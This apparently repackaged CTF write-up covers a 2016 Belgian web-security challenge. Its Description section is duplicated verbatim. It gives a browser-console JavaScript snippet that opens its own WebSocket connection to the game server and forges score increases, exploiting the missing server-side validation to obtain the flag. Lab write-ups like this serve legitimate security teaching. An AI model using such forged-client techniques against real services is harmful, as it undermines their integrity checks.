# Cyber Security Challenge 2016: Tap dat ass part 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B00E45BD98354592`
> Repository: ctfs/write-ups-2016
> Original path: cyber-security-challenge-belgium-2016-qualifiers/Web Security/Tap-dat-ass-part1/README.md
> Source: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/cyber-security-challenge-belgium-2016-qualifiers/Web%20Security/Tap-dat-ass-part1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Cyber Security Challenge Belgium 2016 Qualifiers
**Difficulty:** 

## Description

Category: Web Security Points: 40 Challenge designer: Tom Van Goethem Description: The first part of this challenge is simple, all you need to do is smack enough asses, and you will be presented with a flag! Note: this challenge is built with some of the latest and coolest HTML features. If it does not work in your browser, try using the latest Chrome version. File Here Hint: WebSockets are so much fun! You should try it out for yourself!

## Concept

Category: Web Security Points: 40 Challenge designer: Tom Van Goethem Description: The first part of this challenge is simple, all you need to do is smack enough asses, and you will be presented with a flag! Note: this challenge is built with some of the latest and coolest HTML features. If it does not work in your browser, try using the latest Chrome version. File Here Hint: WebSockets are so much fun! You should try it out for yourself!

## Objective

Reproduce the documented solution for Cyber Security Challenge 2016: Tap dat ass part 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up

## Tools

file

## Phases

### analysis: Write-up

lacking server-side validation should be one of the first things one should check By looking at the server-side code, we can see that the first flag will be sent if our score is higher than 9000 in a certain round. Unfortunately, this is rather hard, if not impossible, to do by hand. There are a few options we can use, but they all come down to the same thing: we need to set up a WebSocket connection with the server by ourselves, and fake our score. In our browser console, we can enter following

```js
var ws = new WebSocket('ws://' + window.location.hostname + ':' + window.location.port + '/ass-tapping');
ws.addEventListener('open', function() {
   ws.send(JSON.stringify({
        "action": "updateDifficulty",
        "parameter": {
            "playerId": "FOOBAR123", // can be pretty much any value
            "difficulty": 31337
        }
    }));
});
ws.addEventListener('message', function(msg) {
    var data = JSON.parse(msg.data);
    if (data.action == 'firstFlag') {
        ws.close();
        alert('Flag: ' + data.parameter);
    }
    else if (data.action == 'update') {
        var round = data.parameter.round;
        ws.send(JSON.stringify({
            "action": "increaseScore",
            "parameter": {
                "playerId": "FOOBAR123",
                "roundNumber": round // this has to to match the actual round number
            }
        }));
    }
});
```

## Source

- Repository: `ctfs/write-ups-2016`
- Path: `cyber-security-challenge-belgium-2016-qualifiers/Web Security/Tap-dat-ass-part1/README.md`
- Commit: `c7fa308d7bec1c276edaed93905e8605ed199aaf`
- URL: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/cyber-security-challenge-belgium-2016-qualifiers/Web%20Security/Tap-dat-ass-part1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
